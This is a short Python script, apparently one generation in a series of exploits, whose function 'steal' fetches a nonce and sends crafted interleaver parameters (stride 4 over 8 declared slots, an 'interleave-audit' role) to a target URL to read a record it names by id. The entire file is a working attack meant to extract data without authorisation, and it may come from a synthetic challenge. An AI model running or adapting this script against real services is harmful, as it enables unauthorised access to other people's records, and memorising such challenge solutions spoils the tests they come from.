#!/usr/bin/env python3
"""Generation 19: non-coprime interleaver stride revisits two of eight slots."""
import sys
from exploits.g19 import nonce, read


def steal(base_url: str, record_id: str) -> str:
    n = nonce(base_url, record_id)
    return read(base_url, record_id, {"role": "interleave-audit", "tag": n % 971,
        "stride": 4, "declared_slots": 8, "trace_checksum": 16})


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
